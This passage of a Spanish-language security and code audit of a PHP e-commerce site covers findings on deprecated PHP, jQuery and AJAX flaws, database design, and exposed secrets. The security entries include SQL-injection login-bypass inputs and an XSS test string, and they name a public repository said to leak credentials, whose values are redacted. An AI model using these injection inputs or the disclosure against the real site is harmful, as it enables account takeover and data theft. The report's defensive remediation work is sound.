#### PHP-003 — `GetSQLValueString` duplicada, sin escapado y con llamada inexistente
- **Categoría:** PHP · **Estado:** Confirmado · **Severidad:** Alta · **Prioridad:** P0
- **Ubicación:** 66 definiciones; doble definición en `admin_precios.php:52-81` y `:83-112`, `admin_precio_envios.php:52-81` y `:83-112`, `admin_productos_otros.php:52-81` y `:89-118`, y equivalentes.
- **Evidencia:** (a) el caso `"text"` solo concatena comillas; (b) la línea de escapado está comentada en 60 archivos; (c) en `admin_precio_envios.php:59` la línea de escapado **activa** invoca `mysql_real_escape_string()`, inexistente en PHP 8 (T3), y es alcanzable (1.ª definición, invocada en `:122-123`).
- **Análisis:** el mismo archivo define la función dos veces; la segunda nunca se registra (`function_exists`), por lo que el código de la segunda —a veces el único con escape— es **código muerto**. En `admin_precio_envios.php` ocurre lo contrario: la versión activa es la que rompe.
- **Impacto:** falsa sensación de seguridad (el código *parece* escapar) + fallo funcional en el alta de tarifas de envío.
- **Recomendación:** eliminar la función y sustituirla por sentencias preparadas; mientras tanto, corregir `admin_precio_envios.php:59` y `:90` a `mysqli_real_escape_string($conexion, …)`.
- **Verificación:** alta de una tarifa de envío en PHP 8 sin error; prueba de inyección con comilla simple en `clave` que debe guardarse literalmente.

#### PHP-004 — `utf8_encode`/`utf8_decode` deprecadas y usadas en cadena
- **Categoría:** PHP · **Estado:** Confirmado · **Severidad:** Media · **Prioridad:** P1
- **Ubicación:** 238 usos. Ejemplos: `index.php:344-347`, `:394-397`, `:448-451`, `:497-500`; `producto_detalle.php:247`; `ajax_contenido_ticket.php:107,124,125,205,270,279,282`; `procesa.php:62,65`; `registrate_procesa.php:65`.
- **Evidencia:** prueba T4: `Deprecated: Function utf8_decode() is deprecated` (PHP 8.2.12). Además, `utf8_encode(utf8_decode($x))` (p. ej. `index.php:465`, `ajax_contenido_borra_prod.php:124`) es una operación **idéntica a `$x`**: no corrige nada.
- **Análisis:** la deprecación es el aviso de una eliminación programada en PHP 9. Las conversiones en cadena no arreglan el problema de fondo (charset mixto en la base, DB-004) y enmascaran el origen de los caracteres corruptos.
- **Impacto:** el sitio dejará de funcionar en PHP 9; hoy contamina los registros con avisos de deprecación.
- **Recomendación:** normalizar la base a `utf8mb4`, fijar `$conexion->set_charset('utf8mb4')` y **eliminar** las 238 llamadas (ninguna es necesaria si la codificación es consistente).
- **Verificación:** `grep -c "utf8_encode\|utf8_decode"` = 0 y los acentos se conservan en alta, listado, detalle y correo.

#### PHP-005 — Código muerto de compatibilidad
- **Categoría:** PHP · **Estado:** Confirmado · **Severidad:** Baja · **Prioridad:** P3
- **Ubicación:** 66 archivos, patrón:
  `if (PHP_VERSION < 6) { $theValue = get_magic_quotes_gpc() ? stripslashes($theValue) : $theValue; }` (p. ej. `index.php:6-8`).
- **Evidencia:** prueba T3: `get_magic_quotes_gpc` **no existe** en PHP 8; la comparación `PHP_VERSION < 6` es siempre falsa porque `PHP_VERSION` se evalúa como número ≥ 7.
- **Análisis:** el bloque nunca se ejecuta, pero si alguien "arreglara" la comparación el sitio fallaría inmediatamente. Es una trampa latente.
- **Impacto:** confusión y riesgo futuro; ruido en la revisión de código.
- **Recomendación:** eliminar el bloque junto con la función (PHP-003).
- **Verificación:** el patrón no aparece en el árbol.

#### PHP-006 — Bucles sobre resultados vacíos y accesos sin `isset`
- **Categoría:** PHP · **Estado:** Confirmado · **Severidad:** Baja · **Prioridad:** P2
- **Ubicación:** `index.php:312-353`, `:364-403`, `:419-457`, `:467-506` (`do…while` con `mysqli_fetch_assoc`, que devuelve `null` si no hay filas); `catalogo.php:95` (`$_GET['letra']==1` sin `isset`);
  `ajax_contenido_ticket.php:134` (`$row_DatosCupon['descuento']` fuera del alcance en que se define).
- **Evidencia:** el `do…while` ejecuta el cuerpo **al menos una vez** aunque no haya filas; a partir de PHP 8, `$row['x']` sobre `null` emite `Warning: Trying to access array offset on value of type null`. En `catalogo.php:95` el acceso a `$_GET['letra']` sin `isset` emite `Warning: Undefined array key`.
- **Análisis:** los avisos son visibles si `display_errors=On` y, en cualquier caso, ensucian los registros y pueden romper respuestas AJAX (el HTML del *warning* se inserta en el fragmento).
- **Impacto:** degradación de la respuesta en el caso vacío (catálogo recién instalado, sección sin discos) y contaminación de la respuesta AJAX.
- **Recomendación:** `while ($row = …)` en lugar de `do…while`; comprobar `isset`/`empty` antes de cada acceso; patrón `?? null`.
- **Verificación:** cargar el inicio con las cuatro tablas de selección vacías y comprobar 0 avisos.

#### PHP-007 — Variables globales y dependencias implícitas
- **Categoría:** PHP · **Estado:** Confirmado · **Severidad:** Media · **Prioridad:** P2
- **Ubicación:** `Connections/conexion.php:7-12` (4 globales + `$conexion`); `rutas_absolutas.php:4`; inclusión de `rutas_absolutas.php` desde `menu.php:88` y `pie.php:18`.
- **Evidencia:** `$ruta_absoluta` se usa en 29 archivos, pero solo se define si la página incluye el menú o el pie; `estampa.php` no incluye `menu.php` y sin embargo usa rutas.
- **Análisis:** el contrato entre archivos es la lista de variables globales, no una interfaz. El orden de inclusión altera el comportamiento, y `include` (no `require`) permite que la página siga sin menú.
- **Impacto:** defectos difíciles de reproducir y dependientes del orden de carga.
- **Recomendación:** sustituir por funciones (`db()` y `base_url()`) definidas en archivos requeridos obligatoriamente.
- **Verificación:** incluir cada página de forma aislada y comprobar que no hay avisos por variable indefinida.

### 18.4 Registro detallado — JavaScript, jQuery y AJAX

#### JS-001 — Tres versiones de jQuery, dos en la misma página
- **Categoría:** JavaScript/AJAX · **Estado:** Confirmado · **Severidad:** Media · **Prioridad:** P2
- **Ubicación:** `js/jquery.js` (1.11.1, cabecera del archivo); `jquery.js` en la raíz (1.6.4); `login.php:139` (CDN 1.12.0) y `login.php:233` (local 1.11.1).
- **Evidencia:** firma de versión en el comentario de cabecera de cada archivo (T10 de evidencias).
- **Análisis:** la segunda carga sobrescribe la primera; los complementos ligados a la primera instancia quedan huérfanos. Las tres versiones están afectadas por vulnerabilidades publicadas de XSS en `.html()`, `$.ajax` y `parseHTML` (mitigadas desde 3.5.0), y por *prototype pollution* (<3.4.0).
- **Impacto:** comportamiento no determinista de los componentes y superficie de XSS en cliente.
- **Recomendación:** una única versión (3.7.x), servida localmente, con `defer`; eliminar `jquery.js` de la raíz y el CDN de `login.php`.
- **Verificación:** una sola etiqueta `<script src="...jquery">` por página; `$.fn.jquery` coherente en consola.

#### JS-002 — Búsqueda incremental sin control
- **Categoría:** JavaScript/AJAX · **Estado:** Confirmado · **Severidad:** Media · **Prioridad:** P2
- **Ubicación:** `novedades.php:98`, `lanzamientos.php:103`, `d_semana.php:96`, `en_detalle.php:97`, `admin_nuevo_otro.php:344,391`, `form_nueva_direccion.php:159`, `menu_RESPALDO_BUSCADOR.php:226`.
- **Evidencia:** patrón `$('#x').keyup(function(){ $('#y').load('endpoint?param=' + valor) })`, sin `setTimeout`, sin `abort()`, sin `.fail()`.
- **Análisis:** una petición por pulsación; si llegan respuestas desordenadas, la interfaz muestra el resultado de una consulta anterior (estado inconsistente). Ante error de red no hay realimentación.
- **Impacto:** carga innecesaria del servidor (una consulta `LIKE '%…%'` por tecla) y resultados incorrectos.
- **Recomendación:** *debounce* de 250-300 ms, `AbortController`/`xhr.abort()`, estado de carga y manejo de error; botón explícito como alternativa accesible.
- **Verificación:** escribir 10 caracteres debe generar 1 petición; con la red cortada debe mostrarse un mensaje.

#### JS-003 — Endpoints que mezclan SQL, lógica y HTML
- **Categoría:** JavaScript/AJAX · **Estado:** Confirmado · **Severidad:** Alta · **Prioridad:** P1
- **Ubicación:** los 12 archivos `ajax_contenido_*.php` (11 funcionales); representativo `ajax_contenido_ticket.php` (338 líneas: consulta, `UPDATE` de estado, envío de correo, HTML y botones).
- **Evidencia:** cada endpoint devuelve HTML completo de un modal y, en la misma ejecución, puede escribir en la base y enviar correo (`:149-172`).
- **Análisis:** al no separar «consultar» de «ejecutar», una petición GET de lectura puede provocar escrituras y envíos. No hay código de estado ni formato de error.
- **Impacto:** imposible distinguir éxito de fallo en el cliente; efectos secundarios en peticiones idempotentes; base de SEC-010.
- **Recomendación:** separar en dos tipos de endpoint: `GET` que devuelve JSON de solo lectura y `POST` que ejecuta acciones y devuelve JSON con código de estado.
- **Verificación:** cada acción administrativa debe tener un único `POST` identificable, con respuesta JSON y código HTTP correcto.

#### JS-004 — Parámetros no codificados
- **Categoría:** JavaScript/AJAX · **Estado:** Confirmado · **Severidad:** Media · **Prioridad:** P2
- **Ubicación:** las 19 llamadas `.load()` (listado completo en §9.4), p. ej. `js_despliega_art.php?nombre_lanzamientos='+nombre_lanzamientos` (`lanzamientos.php:103`), `'js_estados.php?pais='+pais` (`form_nueva_direccion.php:159`).
- **Evidencia:** ninguna invocación usa `encodeURIComponent` ni `$.param`; solo `js/ticket_handler.js:17` codifica (`encodeURIComponent(idPedido)`).
- **Análisis:** un `&`, `#` o `%` en el nombre de un artista o de una ciudad rompe la petición o la trunca. Combinado con SEC-012, un `'` permite inyectar.
- **Impacto:** búsquedas fallidas con nombres reales ("Silvio Rodríguez & …", "México #2") y vector de inyección adicional.
- **Recomendación:** `encodeURIComponent(valor)` siempre, o `$.get(url, {param: valor})`.
- **Verificación:** buscar un artista cuyo nombre contenga `&` y `'` y obtener resultados correctos.

#### JS-005 — Inserción de HTML del servidor en el DOM
- **Categoría:** JavaScript/AJAX · **Estado:** Confirmado · **Severidad:** Alta · **Prioridad:** P1
- **Ubicación:** `js/ticket_handler.js:65`, `:71`, `:74`, `:78-86`, `:133-155` (`document.write`).
- **Evidencia:** `modalContent.innerHTML = content;` donde `content` es `xhr.responseText` (HTML del servidor que contiene datos de cliente sin escapar); y `printWindow.document.write(...)` con el mismo contenido.
- **Análisis:** el sink está en un archivo **nuevo**, escrito al margen del patrón histórico: demuestra que el defecto se está reintroduciendo. Es la mitad delantera de la cadena de SEC-015.
- **Impacto:** XSS almacenado con ejecución en el contexto del panel administrativo.
- **Recomendación:** consumir JSON y construir el DOM con `textContent`/`createElement`; prohibir `innerHTML` con datos de servidor; para impresión, abrir una plantilla propia y rellenar con `textContent`.
- **Verificación:** registrar un usuario con `<img src=x onerror=alert(1)>` en el nombre y comprobar que el ticket lo muestra como texto literal.

#### JS-006 — Validación solo en cliente y archivos JS inválidos
- **Categoría:** JavaScript/AJAX · **Estado:** Confirmado · **Severidad:** Media · **Prioridad:** P2
- **Ubicación:** `js/valida_registro.js`, `js/valida_direccion_nueva.js`, `js/valida_cupon_*.js`, `valida_psw.php`; `funciones.js` (raíz); `js/index.php`.
- **Evidencia:** `funciones.js` contiene comentarios HTML (`<!--  INICIO PARTE 2   -->`) que no son JavaScript válido; `js/index.php` es un archivo de JavaScript con extensión `.php` que ejecuta PHP; `valida_psw.php` valida contraseñas solo con `alert()` y no es invocado desde ningún formulario; `registrate_procesa.php:64-71` inserta los datos **sin validación de servidor**.
- **Análisis:** la validación existe solo donde el atacante puede omitirla. El único control real del registro es el captcha, cuyas claves están expuestas (SEC-004).
- **Impacto:** alta de datos basura, correos inválidos y usuarios con contraseñas de 1 carácter.
- **Recomendación:** duplicar las reglas en el servidor (longitud, formato de correo, unicidad) y devolver errores por campo; eliminar `funciones.js`, `js/index.php` y `valida_psw.php` (o convertirlo en parte del formulario real).
- **Verificación:** `POST` directo a `registrate_procesa.php` con campos vacíos debe ser rechazado por el servidor.

### 18.5 Registro detallado — Base de datos

#### DB-001 — Sin claves foráneas ni restricciones de unicidad
- **Categoría:** Base de datos · **Estado:** Confirmado · **Severidad:** Alta · **Prioridad:** P2
- **Ubicación:** `script_BD/fonartecommerce.sql` — 24 `CREATE TABLE`, 48 sentencias `ALTER TABLE` que solo añaden `ADD PRIMARY KEY (id)`.
- **Evidencia:** 0 coincidencias de `FOREIGN KEY` o `ADD CONSTRAINT`; 0 de `UNIQUE`.
- **Análisis:** la integridad se mantiene (o no) en la aplicación, que no la valida. Consecuencias observables en el código: `pedido_productos` puede quedar sin `pedido` cuando el flujo falla a mitad (§10.6); `usuarios.usr` y `usuarios_ecommerce.email` admiten duplicados, lo que rompe el *login* (la consulta devuelve la primera fila) y permite registrar dos veces el mismo correo; `productos.sku` admite duplicados.
- **Impacto:** datos huérfanos y duplicados; imposibilidad de confiar en la base como fuente de verdad.
- **Recomendación:** añadir `FOREIGN KEY` con `ON DELETE RESTRICT` en las relaciones principales y `UNIQUE` en `usuarios.usr`, `usuarios_ecommerce.email` y `productos.sku` **después** de limpiar los duplicados existentes (requiere consulta previa de detección).
- **Verificación:** intento de insertar dos usuarios con el mismo `usr` debe fallar en la base, no solo en la aplicación.

#### DB-002 — Cero índices secundarios
- **Categoría:** Base de datos · **Estado:** Confirmado · **Severidad:** Alta · **Prioridad:** P2
- **Ubicación:** todas las tablas del dump.
- **Evidencia:** 0 sentencias `KEY`/`INDEX` además de la primaria (T10).
- **Análisis:** las consultas del sistema filtran y unen por columnas sin índice: `productos.prendido`, `productos.categoria`, `productos.genero`, `productos.artista`, `pedido.id_usuario`, `pedido.estatus`, `pedido.fecha`, `pedido_productos.id_pedido`, `carrito.id_usr`, `cupon.codigo`, `cupon.usado_por_pedido`, `direcciones.id_usr`. La consulta del contador del carrito se ejecuta en **cada** página pública (`menu.php:56,69`). Agravante: `productos.genero` y `productos.clave_precio` son `text` (DB-003), por lo que **ni siquiera se podría usar** un índice en esos `JOIN`.
- **Impacto:** degradación lineal (y luego cuadrática) con el crecimiento del catálogo y del histórico de pedidos. La magnitud exacta exige `EXPLAIN` sobre datos reales: **no se afirma un tiempo de respuesta**.
- **Recomendación:** crear índices en: `productos(prendido)`, `productos(categoria, prendido)`, `productos(artista)`, `pedido(id_usuario)`, `pedido(estatus)`, `pedido(fecha)`, `pedido_productos(id_pedido)`, `carrito(id_usr)`, `cupon(codigo)` (único), `direcciones(id_usr)`; y normalizar antes los tipos de `productos.genero`, `genero2`, `genero3`, `clave_precio` a `INT`/`VARCHAR` adecuados.
- **Verificación:** `EXPLAIN` de las 12 consultas críticas muestra `type` distinto de `ALL` y ausencia de `Using filesort` en los ordenamientos principales.

#### DB-003 — Tipos de datos inadecuados
- **Categoría:** Base de datos · **Estado:** Confirmado · **Severidad:** Alta · **Prioridad:** P2
- **Ubicación:** `productos.genero`, `genero2`, `genero3`, `clave_precio` (`text`); `pedido.total`, `subtotal_productos`, `precio_envio` (`int`); `carrito.precio` (`int`); `pedido_productos.precio`, `precio_final` (`int`).
- **Evidencia:** sentencias `CREATE TABLE` del dump (§10.3); el código formatea los importes como `"$".$precio.".00"` (`ajax_contenido_ticket.php:207,219,244,253`), lo que confirma que son enteros.
- **Análisis:** (a) los `JOIN` sobre columnas `text` con `int` fuerzan conversión implícita e impiden el uso de índices; (b) los importes como enteros hacen imposible representar centavos: cualquier precio con decimales se trunca silenciosamente y el total del pedido puede no coincidir con la suma real; (c) `descripcion_estatus` duplica el estado y puede contradecirlo.
- **Impacto:** errores de facturación por redondeo y consultas ineficientes.
- **Recomendación:** migrar los importes a `DECIMAL(10,2)` y los identificadores a `INT UNSIGNED`; mantener `estatus` como `TINYINT` con tabla de catálogo y eliminar `descripcion_estatus` (o derivarla).
- **Verificación:** un producto de 199.99 debe conservarse y sumar exactamente en el pedido.

#### DB-004 — Charset mixto
- **Categoría:** Base de datos · **Estado:** Confirmado · **Severidad:** Media · **Prioridad:** P2
- **Ubicación:** 13 tablas `latin1` (`categoria`, `cat_otros`, `cat_tallas`, `d_semana`, `en_detalle`, `genero`, `lanzamientos`, `novedades`, `precios`, `productos`, `productos_otros`, `usuarios`) y 11 `utf8mb3`; columnas forzadas a `utf8` en `productos.p`, `productos.promo`, `pedido.*`, `usuarios_ecommerce.*`.
- **Evidencia:** §10.4; más `.htaccess:1` (`AddDefaultCharset UTF-8`), que declara una codificación que el contenido no siempre tiene.
- **Análisis:** es la causa raíz de los 238 `utf8_encode/decode` (PHP-004) y de los caracteres corruptos visibles en los propios comentarios del código (`Ã‘`, `Ã³`). `utf8mb3` no admitirá emojis ni caracteres fuera del plano básico.
- **Impacto:** nombres de artista con acentos pueden corromperse según la ruta (base → PHP → HTML); los correos pueden llegar con caracteres erróneos.
- **Recomendación:** migración planificada a `utf8mb4` con `utf8mb4_unicode_ci`, `set_charset('utf8mb4')` en la conexión y eliminación de las conversiones en PHP.
- **Verificación:** alta y visualización de un artista con `ñ`, `á` y un emoji en las cuatro rutas críticas (alta, listado, ficha, correo).

#### DB-005 — Consultas ineficientes
- **Categoría:** Base de datos · **Estado:** Confirmado · **Severidad:** Media · **Prioridad:** P2
- **Ubicación:** `SELECT *`: 150 usos. `ORDER BY RAND()`: `index.php:65,103,140,177`; `producto_detalle.php:153,184`; `producto_detalle_otro.php:111`. `LIKE '%…%'`: `js_despliega_art.php:126,147,166,187,219`.
- **Evidencia:** conteos por patrón sobre los 119 archivos de la raíz.
- **Análisis:** `SELECT *` impide consultas de cobertura y transfiere columnas `text` no usadas; `ORDER BY RAND()` sin `LIMIT` ordena el catálogo completo cuatro veces por visita al inicio; el comodín inicial anula cualquier índice.
- **Impacto:** el coste del inicio crece con el catálogo marcado, no con lo que se muestra.
- **Recomendación:** seleccionar columnas explícitas, añadir `LIMIT`, sustituir `RAND()` por una selección basada en `id` aleatorio (`WHERE id >= (SELECT FLOOR(RAND()*MAX(id)))`) o por una tabla de "destacados" cacheada; usar `FULLTEXT` para la búsqueda por nombre.
- **Verificación:** `EXPLAIN` y comparación de filas examinadas antes y después sobre una réplica de datos.

#### DB-006 — Cero sentencias preparadas y cero transacciones
- **Categoría:** Base de datos · **Estado:** Confirmado · **Severidad:** Alta · **Prioridad:** P1
- **Ubicación:** todo el árbol; flujo representativo `ajax_contenido_selecciona_dir.php:177-297`.
- **Evidencia:** 0 `mysqli_prepare`, 0 `bind_param`, 0 `begin_transaction`/`commit`/`rollback`.
- **Análisis:** sin preparadas, la inyección es estructural (SEC-012); sin transacciones, el alta de pedido no es atómica. El uso de `SELECT max(id) FROM pedido WHERE id_usuario=…` (`:191`) para recuperar el pedido recién creado es una condición de carrera.
- **Impacto:** corrupción de pedidos y de cupones; base de los hallazgos económicos.
- **Recomendación:** envolver el alta de pedido en una transacción con `SELECT … FOR UPDATE` o `last_insert_id()`; usar preparadas en toda la capa de datos.
- **Verificación:** prueba de concurrencia (dos altas simultáneas) que no debe generar pedidos con líneas cruzadas.

#### DB-007 — Dump desactualizado como única referencia
- **Categoría:** Base de datos · **Estado:** Confirmado · **Severidad:** Media · **Prioridad:** P2
- **Ubicación:** `script_BD/fonartecommerce.sql`.
- **Evidencia:** contiene 25 filas en `productos`, mientras que `img/caratulas/` tiene 1 517 archivos y el sitio opera con un catálogo mucho mayor.
- **Análisis:** es simultáneamente (a) el único esquema disponible, (b) un respaldo incompleto y (c) un archivo público con datos personales. No existe ningún mecanismo de migraciones, por lo que el esquema de producción es desconocido.
- **Impacto:** cualquier cambio de esquema se hace a ciegas; imposibilidad de reconstruir el entorno.
- **Recomendación:** obtener un `mysqldump --no-data` de producción (solo esquema), versionarlo como línea base y adoptar migraciones incrementales numeradas.
- **Verificación:** `SHOW CREATE TABLE` de producción coincide con el esquema versionado.

### 18.6 Registro detallado — Seguridad

#### SEC-001 — Credenciales de infraestructura en `pass .txt` versionado en repositorio público
- **Categoría:** Seguridad (exposición de secretos) · **Estado:** Confirmado · **Severidad:** Crítica · **Prioridad:** P0
- **Ubicación:** `pass .txt` (raíz del proyecto, 1 628 bytes). Rastreado por Git; 5 commits en su historial (`73efe18`, `c36142c`, `951a4e5`, `b07a720`, `5858030`).
- **Evidencia:** el archivo contiene credenciales del panel de hosting, de un servidor SQL en Azure, de cuentas de correo, de una cuenta de GitHub y códigos de respaldo de doble factor, además de enlaces a informes. Todos los valores se sustituyen por `[REDACTADO]`. El `.gitignore` incluye el patrón `pass*.txt`, pero **el archivo ya estaba rastreado** y `.gitignore` no afecta a archivos ya versionados. El remoto `https://github.com/FonarteLatino/www.fonartelatino.com.git` responde **HTTP 200** sin autenticación (T5).
- **Análisis:** el agravante decisivo no es la existencia del archivo —frecuente en proyectos heredados— sino que esté **rastreado, conservado en el historial y publicado en un repositorio público**. La rotación de credenciales no elimina el acceso al historial: los valores anteriores seguirán siendo legibles en los *commits* antiguos hasta que se reescriba el historial.
- **Impacto:** compromiso de la infraestructura completa: acceso al hosting, a la base de datos de producción, a las cuentas de correo corporativo (con posibilidad de suplantación y de restablecer contraseñas de terceros), a la organización de GitHub y a los mecanismos de segundo factor.
- **Recomendación:** ejecutar el procedimiento de contención de §11.9 en el orden indicado (rotar → revocar → privatizar → purgar historial → retirar del *webroot* → reescribir configuración → verificar). No basta con borrar el archivo.
- **Verificación:** `git log --all -- "pass .txt"` no devuelve resultados tras la purga; `curl` a la URL pública devuelve 404; las credenciales antiguas ya no autentican.

#### SEC-002 — Credenciales de base de datos en el repositorio
- **Categoría:** Seguridad · **Estado:** Confirmado · **Severidad:** Crítica · **Prioridad:** P0
- **Ubicación:** `Connections/conexion.php:20-26` (bloque «SERVIDOR DE PRUBA») y `:29-39` (bloque «SERVIDOR DE PRODUCCION»).
- **Evidencia:** ambos bloques comentados contienen host, nombre de base, usuario y contraseña en claro (`$username_conexion`, `$password_conexion = "[REDACTADO]"`). El archivo está rastreado por Git y es accesible por HTTP en `/Connections/conexion.php`.
- **Análisis:** las credenciales de producción se conservan dentro del código para permitir el despliegue manual (ARC-003), por lo que están presentes en todas las copias del repositorio y en todos los clones de los desarrolladores.
- **Impacto:** acceso directo y completo a la base de datos de producción (datos personales de clientes, pedidos, administradores) sin pasar por la aplicación.
- **Recomendación:** rotar la contraseña del usuario de base de datos; eliminar los bloques comentados; mover la configuración a variables de entorno fuera del *document root*; restringir el usuario de aplicación a los privilegios mínimos necesarios (`SELECT, INSERT, UPDATE, DELETE` sobre el esquema, sin `DROP`, `ALTER` ni `FILE`); denegar el acceso HTTP al directorio `Connections/`.
- **Verificación:** el repositorio no contiene cadenas de contraseña; el usuario antiguo ya no puede conectar; `curl` a `/Connections/conexion.php` devuelve 403.

#### SEC-003 — Contraseña de cuenta de correo en texto plano
- **Categoría:** Seguridad · **Estado:** Confirmado · **Severidad:** Crítica · **Prioridad:** P0
- **Ubicación:** `configuraciones_email.php:23` (`$psw_de = "[REDACTADO]"`); consumida por los 9 archivos `mail_*.php` en la autenticación SMTP.
- **Evidencia:** el archivo es rastreado por Git y accesible por HTTP. Contiene además correos personales del equipo (dato personal innecesario en el código).
- **Análisis:** la cuenta emisora es la que da credibilidad a los correos del sitio (confirmaciones de compra, avisos de pedido). Su compromiso permite enviar correo en nombre de la marca, leer respuestas y, con frecuencia, restablecer contraseñas de otros servicios que usan ese buzón.
- **Impacto:** suplantación de correo corporativo, *phishing* a clientes y reputación de dominio comprometida (listas negras).
- **Recomendación:** rotar la contraseña; mover a variable de entorno; restringir la cuenta a envío SMTP; configurar SPF, DKIM y DMARC; revisar el historial de envíos; sacar los correos personales del código.
- **Verificación:** el archivo no contiene contraseñas; los correos transaccionales siguen enviándose con la nueva credencial.

#### SEC-004 — Claves secretas de reCAPTCHA hardcodeadas
- **Categoría:** Seguridad · **Estado:** Confirmado · **Severidad:** Alta · **Prioridad:** P0
- **Ubicación:** `procesa.php:6` (`$secret = "[REDACTADO]"`); `registrate_procesa.php:46`; y un tercer secreto en el comentario de `registrate_procesa.php:45`.
- **Evidencia:** las tres claves están en claro y versionadas; el repositorio es público (T5).
- **Análisis:** el secreto es lo único que garantiza que el token de captcha fue emitido para este sitio. Con el secreto, un atacante puede resolver captchas por un servicio de terceros y automatizar el alta de usuarios y el envío de comentarios.
- **Impacto:** anulación de la única protección antispam del sitio; alta masiva de cuentas y de registros en `contacto`.
- **Recomendación:** regenerar el par de claves en la consola de reCAPTCHA; mover el secreto a configuración; validar `hostname` y `action` en la respuesta de Google; añadir *rate limiting* por IP.
- **Verificación:** un token obtenido desde otro dominio debe ser rechazado; el alta automatizada sin captcha válido debe fallar.

#### SEC-005 — Dump de base de datos descargable por HTTP
- **Categoría:** Seguridad · **Estado:** Confirmado · **Severidad:** Crítica · **Prioridad:** P0
- **Ubicación:** `script_BD/fonartecommerce.sql` (2.27 MB). El `script_BD/index.php` solo contiene `header("Location: ../index.php")`, que **no protege** el archivo `.sql`.
- **Evidencia:** el dump incluye `usuarios` (5 filas con `usr` y `psw` en texto plano), `usuarios_ecommerce`, `direcciones`, `pedido`, `contacto`. Rastreado por Git y accesible por HTTP.
- **Análisis:** la única mitigación presente es un `index.php` que redirige la navegación del directorio; no es un control de acceso. Cualquier petición directa al archivo obtiene el volcado completo.
- **Impacto:** exfiltración de datos personales de clientes (nombre, correo, teléfono, dirección) y de credenciales administrativas; incidente de protección de datos con posibles obligaciones legales de notificación.
- **Recomendación:** **primero** generar un respaldo privado y verificado fuera del *webroot* (OPS-005); **después** eliminar el dump del *webroot*, purgar el historial y añadir `Require all denied` para `script_BD/` y para las extensiones `.sql`, `.md`, `.txt`, `.xlsx`, `.docx`.
- **Verificación:** `curl https://<sitio>/script_BD/fonartecommerce.sql` devuelve 403/404; el respaldo privado existe y se ha probado su restauración.

#### SEC-006 — Inyección SQL en el inicio de sesión administrativo
- **Categoría:** Seguridad · **Estado:** Confirmado · **Severidad:** Crítica · **Prioridad:** P0
- **Ubicación:** `login.php:57` — `$LoginRS__query="SELECT * FROM usuarios WHERE usr='".$loginUsername."' AND psw='".$password."'";`
- **Evidencia:** concatenación directa de `$_POST['usr']` (línea 49) y `$_POST['psw']` (línea 50) sin escapado ni sentencia preparada; `GetSQLValueString` **no** se usa aquí aunque está definida en el mismo archivo (línea 15, con el escape comentado).
- **Análisis:** condición suficiente: conocer la ruta del *login* (documentada en el propio `README.md:189`). Con `usr=admin' OR '1'='1' -- &psw=x` la consulta devuelve filas, `mysqli_num_rows()` es distinto de 0 (línea 60) y se establece `$_SESSION['MM_Username_Panel']` (línea 69). No se requiere conocimiento previo de ninguna contraseña.
- **Impacto:** control administrativo total del catálogo, precios, pedidos y datos de clientes; escalada desde Internet sin credenciales.
- **Recomendación:** usar `mysqli_prepare` con `bind_param`, comparar con `password_verify` (SEC-008), regenerar el identificador de sesión (SEC-021), limitar intentos por IP y cuenta, y añadir segundo factor.
- **Verificación:** `usr=admin' OR '1'='1' -- ` debe devolver error de credenciales; revisar los registros de acceso en busca de intentos previos.

#### SEC-007 — Inyección SQL en el inicio de sesión de clientes
- **Categoría:** Seguridad · **Estado:** Confirmado · **Severidad:** Crítica · **Prioridad:** P0
- **Ubicación:** `cuenta.php:67` — `sprintf("SELECT * FROM usuarios_ecommerce WHERE email=%s AND psw=%s", GetSQLValueString($_POST['email'],"text"), GetSQLValueString($_POST['psw'],"text"))`.
- **Evidencia:** `GetSQLValueString` en el caso `"text"` solo agrega comillas (PHP-003), por lo que el valor se inserta literalmente entre comillas sin escapar.
- **Análisis:** mismo patrón que SEC-006, con la variante de que aquí la función de escapado se *invoca* y da una falsa apariencia de seguridad. Una comilla simple en `email` permite reescribir la condición y autenticarse como cualquier cliente.
- **Impacto:** acceso a cuentas ajenas, incluidos pedidos y direcciones; base para modificar pedidos ajenos.
- **Recomendación:** idéntica a SEC-006 (preparadas + `password_verify`), aplicada también a `registrate_procesa.php:68-69`.
- **Verificación:** `email=a' OR '1'='1` debe ser rechazado; prueba unitaria de la capa de datos con comillas.

#### SEC-008 — Contraseñas en texto plano
- **Categoría:** Seguridad · **Estado:** Confirmado · **Severidad:** Crítica · **Prioridad:** P0
- **Ubicación:** esquema (`usuarios.psw text`, `usuarios_ecommerce.psw text`); inserción `registrate_procesa.php:64-71`; comparación `login.php:57`, `cuenta.php:67`; almacenamiento en sesión `cuenta.php:84`.
- **Evidencia:** el dump contiene 5 filas de `usuarios` cuyos valores de `psw` tienen 5-8 caracteres y **ninguna firma de hash** (ni bcrypt `$2y$`, ni MD5/40 hex, ni SHA-256); verificado programáticamente sin exponer valores (§T8). El código no usa `password_hash` en ningún punto (0 ocurrencias).
- **Análisis:** no existe ninguna función de derivación de clave en todo el sistema. Cualquier lectura de la tabla —por SEC-002, SEC-005, SEC-012 o por acceso directo a la base— entrega contraseñas utilizables de inmediato, sin trabajo de ruptura.
- **Impacto:** reutilización de credenciales en otros servicios; imposibilidad de distinguir un acceso legítimo de uno fraudulento; incumplimiento de buenas prácticas elementales.
- **Recomendación:** migrar a `password_hash(PASSWORD_DEFAULT)`; forzar el cambio de contraseña en el siguiente inicio de sesión (rehash progresivo con `password_needs_rehash`); no almacenar la contraseña en la sesión (SEC-027).
- **Verificación:** la columna `psw` contiene cadenas con prefijo `$2y$`/`$argon2`; `login` funciona con las contraseñas migradas; ninguna contraseña en claro es recuperable.

#### SEC-009 — Endpoints AJAX administrativos sin autenticación
- **Categoría:** Seguridad · **Estado:** Confirmado · **Severidad:** Crítica · **Prioridad:** P0
- **Ubicación:** `ajax_contenido_borra_prod.php` (UPDATE `:41-49`), `ajax_contenido_borra_prod_otro.php` (UPDATE `:65-72`), `ajax_contenido_borra_dir.php` (DELETE `:46-52`), `ajax_contenido_categoria.php` (UPDATE `:39-45`), `ajax_contenido_genero.php` (UPDATE `:39-45`), `ajax_contenido_precio.php` (UPDATE `:39-45`), `ajax_contenido_precio_envio.php` (UPDATE `:39-46`), `ajax_contenido_ticket.php` (UPDATE `:149-172`), `ajax_contenido_edita_cupon.php` (consulta de cupones).
- **Evidencia:** ninguno de esos archivos contiene `session_start()` (salvo dos excepciones documentadas) ni la comprobación `MM_Username_Panel`; se buscó `auto_prepend_file`, `.htaccess` en el directorio y guarda en archivo incluido: **no existen**. Contraste: las páginas que abren los modales (`admin_productos.php:39`, `admin_generos.php:39`, …) **sí** la tienen.
